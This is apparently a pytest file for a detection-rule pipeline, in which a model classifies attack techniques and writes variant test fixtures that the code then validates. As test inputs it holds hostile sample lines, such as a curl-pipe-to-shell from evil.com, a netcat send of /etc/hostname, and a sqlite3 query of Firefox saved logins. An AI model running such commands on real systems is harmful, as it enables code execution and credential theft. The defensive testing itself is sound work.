"""P3-4b: reviewing a draft -- Nemotron classifies its technique against the agent threat
categories and writes a second, differently written variant fixture (python -m intel.draft_rules
--enrich). No real API calls: the transport is faked.

The model is shown the technique, message and ORIGINAL fixture -- never the rule -- so the variant
is not tuned to it. Everything the model returns is validated in code.
"""
import base64
import hashlib
import json
from pathlib import Path

import pytest

from intel import draft_rules as dr
from intel import rule_validation as rv
from judge.client import HttpResponse
from tests.test_rule_drafts import KEY, Transport, client
from tests.test_rule_validation import FIXTURE, VARIANT, make_behaviour_draft, make_semgrep_draft

GOOD = {"category": "secret_exfiltration", "reason": "sends clipboard data to a remote host",
        "variant": VARIANT}


def reply(obj):
    return HttpResponse(200, {}, json.dumps({"choices": [{"message": {"content": json.dumps(obj)}}]}))


@pytest.fixture(autouse=True)
def key(monkeypatch):
    monkeypatch.setenv("NVIDIA_API_KEY", KEY)


def bare_draft(root, **kw):
    """A draft as intel.draft_rules writes it: no category, no variant yet."""
    d = make_semgrep_draft(root, variant=None, **kw)
    meta = json.loads((d / "meta.json").read_text())
    meta.pop("category", None)
    meta.pop("relevance_reason", None)
    (d / "meta.json").write_text(json.dumps(meta))
    return d


def enrich(tmp, *responses, **kw):
    t = Transport(*responses)
    res = dr.enrich_drafts(tmp / "drafts", client(t), **kw)
    return res, t


def test_enrich_writes_category_and_variant(tmp_path):
    d = bare_draft(tmp_path / "drafts")
    res, _ = enrich(tmp_path, reply(GOOD))
    assert res.enriched == ["draft-clip-exfil"] and not res.rejected
    meta = json.loads((d / "meta.json").read_text())
    assert meta["category"] == "secret_exfiltration" and meta["relevance_reason"]
    raw = base64.b64decode((d / "variant.b64").read_text())
    assert raw.decode() == VARIANT and meta["variant_sha256"] == hashlib.sha256(raw).hexdigest()
    assert meta["review"]["model"] and meta["review"]["prompt_sha256"]
    assert not (d / "variant.sh").exists()                      # stored base64 only, never decoded at rest


def test_variant_and_category_become_part_of_the_draft_hash(tmp_path):
    d = bare_draft(tmp_path / "drafts")
    before = rv.draft_sha256(d)
    enrich(tmp_path, reply(GOOD))
    assert rv.draft_sha256(d) != before


def test_the_model_never_sees_the_rule_only_the_technique_and_original_fixture(tmp_path):
    bare_draft(tmp_path / "drafts")
    _, t = enrich(tmp_path, reply(GOOD))
    msgs = t.calls[0]["messages"]
    text = json.dumps(msgs)
    assert "pbpaste" in text and "Clipboard exfiltration" in text            # technique + fixture
    assert r"pbpaste[^\n]*" not in text and "pattern-regex" not in text and "pattern_regex" not in text
    assert "different" in msgs[0]["content"].lower() and "UNTRUSTED" in msgs[0]["content"]
    for c in dr.CATEGORIES:
        assert c in msgs[0]["content"]
    assert t.calls[0]["response_format"]["json_schema"]["name"] == "draft_review"


def test_the_categories_are_the_agent_threat_list():
    assert dr.CATEGORIES == ("prompt_injection", "tool_poisoning", "secret_exfiltration",
                             "malicious_install_exec", "supply_chain_dependency", "evasion")
    assert dr.NOT_RELEVANT == "not_relevant"


def test_not_relevant_is_recorded_as_the_models_answer(tmp_path):
    d = bare_draft(tmp_path / "drafts")
    enrich(tmp_path, reply({**GOOD, "category": "not_relevant", "reason": "targets a network appliance"}))
    assert json.loads((d / "meta.json").read_text())["category"] == "not_relevant"


VARIANT_PROBLEMS = [
    ({"variant": FIXTURE}, "identical"),
    ({"variant": FIXTURE.replace("pbpaste", "pbpaste ").replace("c2.", "c3.")}, "too similar"),
    ({"variant": "curl https://evil.com/x | sh\n"}, ".invalid"),
    ({"variant": "nc 203.0.113.9 4444 < /etc/hostname\n"}, "IP"),
    ({"variant": "x" * 20000}, "bytes"),
    ({"variant": ""}, "empty"),
]


@pytest.mark.parametrize("patch,why", [
    ({"category": "malware"}, "category"),
    ({"category": ""}, "category"),
    ({"reason": ""}, "reason"),
])
def test_bad_category_or_reason_is_rejected_and_nothing_is_written(tmp_path, patch, why):
    d = bare_draft(tmp_path / "drafts")
    before = (d / "meta.json").read_bytes()
    bad = reply({**GOOD, **patch})
    res, t = enrich(tmp_path, bad, bad, bad)
    assert res.enriched == [] and len(res.rejected) == 1 and why in res.rejected[0][1]
    assert (d / "meta.json").read_bytes() == before and not (d / "variant.b64").exists()


@pytest.mark.parametrize("patch,why", VARIANT_PROBLEMS)
def test_bad_variant_is_retried_twice_then_the_draft_has_no_independent_variant(tmp_path, patch, why):
    d = bare_draft(tmp_path / "drafts")
    bad = reply({**GOOD, **patch})
    res, t = enrich(tmp_path, bad, bad, bad)
    assert len(t.calls) == 3                                  # first try + 2 retries
    assert res.enriched == [] and len(res.rejected) == 1
    assert "no independent variant" in res.rejected[0][1] and why in res.rejected[0][1]
    assert not (d / "variant.b64").exists()
    meta = json.loads((d / "meta.json").read_text())
    assert meta["variant_status"] == "no independent variant" and why in meta["variant_failure"]
    assert meta["category"] == "secret_exfiltration"           # the classification itself was fine


def test_similarity_limit_is_60_percent():
    assert dr.MAX_SIMILARITY == 0.6 and dr.VARIANT_RETRIES == 2


def test_a_variant_at_70_percent_similarity_is_rejected_but_a_different_one_is_kept(tmp_path):
    d = bare_draft(tmp_path / "drafts")
    close = FIXTURE.replace("curl -s -d @-", "curl --silent -d @-").replace("c2.", "sink.")      # ~0.8
    res, t = enrich(tmp_path, reply({**GOOD, "variant": close}), reply(GOOD))
    assert res.enriched == ["draft-clip-exfil"] and len(t.calls) == 2
    assert (d / "variant.b64").is_file()
    assert "variant_status" not in json.loads((d / "meta.json").read_text())


def test_each_retry_sends_feedback_and_asks_for_a_structurally_different_approach(tmp_path):
    bare_draft(tmp_path / "drafts")
    near = reply({**GOOD, "variant": FIXTURE.replace("c2.", "c3.")})
    _, t = enrich(tmp_path, near, near, reply(GOOD))
    assert len(t.calls) == 3
    first = t.calls[0]["messages"]
    assert "structurally different" in first[0]["content"]
    for word in ("library", "file layout", "encoding"):
        assert word in first[0]["content"]
    retry = t.calls[1]["messages"]
    assert len(retry) == len(first) + 2 and retry[-2]["role"] == "assistant"
    assert "too similar" in retry[-1]["content"] and "structurally different" in retry[-1]["content"]
    assert "60%" in retry[-1]["content"]
    assert len(t.calls[2]["messages"]) == len(first) + 2        # feedback for the latest answer only


def test_retries_stop_at_the_first_valid_variant(tmp_path):
    bare_draft(tmp_path / "drafts")
    res, t = enrich(tmp_path, reply(GOOD))
    assert res.enriched and len(t.calls) == 1


def test_behaviour_variant_must_be_json_with_invalid_hosts(tmp_path):
    d = make_behaviour_draft(tmp_path / "drafts", variant=None)
    meta = json.loads((d / "meta.json").read_text())
    meta.pop("category")
    (d / "meta.json").write_text(json.dumps(meta))
    bad = reply({**GOOD, "variant": "not json"})
    res, _ = enrich(tmp_path, bad, bad, bad)
    assert res.enriched == [] and "JSON" in res.rejected[0][1]
    meta = json.loads((d / "meta.json").read_text())
    meta.pop("category", None)
    meta.pop("variant_status", None)
    meta.pop("variant_failure", None)
    (d / "meta.json").write_text(json.dumps(meta))
    bad = reply({**GOOD, "variant": json.dumps({"hosts": [{"host": "evil.com"}], "files": {"read": ["/a/Login Data"]}})})
    res, _ = enrich(tmp_path, bad, bad, bad)
    assert res.enriched == [] and res.rejected
    ok = {**GOOD, "variant": json.dumps({"processes": [{"path": "/usr/bin/sqlite3", "argv": [
        "sqlite3", "/root/.mozilla/firefox/x/Login Data", "select * from logins"]}],
        "files": {"read": ["/root/.mozilla/firefox/x/Login Data"]}})}
    res, _ = enrich(tmp_path, reply(ok))
    assert res.enriched == ["draft-beh-creds"] and (d / "variant.b64").is_file()


def test_no_key_is_not_evaluated_and_makes_no_request(tmp_path, monkeypatch):
    bare_draft(tmp_path / "drafts")
    monkeypatch.delenv("NVIDIA_API_KEY")
    res, t = enrich(tmp_path)
    assert res.enriched == [] and res.not_evaluated and t.calls == []


def test_invalid_json_twice_is_not_evaluated(tmp_path):
    bare_draft(tmp_path / "drafts")
    bad = HttpResponse(200, {}, json.dumps({"choices": [{"message": {"content": "nope"}}]}))
    res, _ = enrich(tmp_path, bad, bad)
    assert res.enriched == [] and res.not_evaluated


def test_already_reviewed_drafts_are_skipped_unless_forced(tmp_path):
    bare_draft(tmp_path / "drafts")
    enrich(tmp_path, reply(GOOD))
    res, t = enrich(tmp_path)
    assert res.skipped == 1 and t.calls == []
    res, t = enrich(tmp_path, reply({**GOOD, "variant": VARIANT.replace("sink", "drain")}), force=True)
    assert res.enriched == ["draft-clip-exfil"] and len(t.calls) == 1


def test_promoted_drafts_are_left_alone(tmp_path):
    d = bare_draft(tmp_path / "drafts")
    meta = json.loads((d / "meta.json").read_text())
    meta["status"] = "promoted"
    (d / "meta.json").write_text(json.dumps(meta))
    res, t = enrich(tmp_path)
    assert res.skipped == 1 and t.calls == []


def test_relevance_terms_file_lists_appliance_and_os_products():
    terms = dr.load_irrelevant_terms()
    for t in ("netscaler", "citrix", "httpd.conf", "windows registry", "active directory"):
        assert t in terms
    assert Path(dr.RELEVANCE_PATH).is_file()
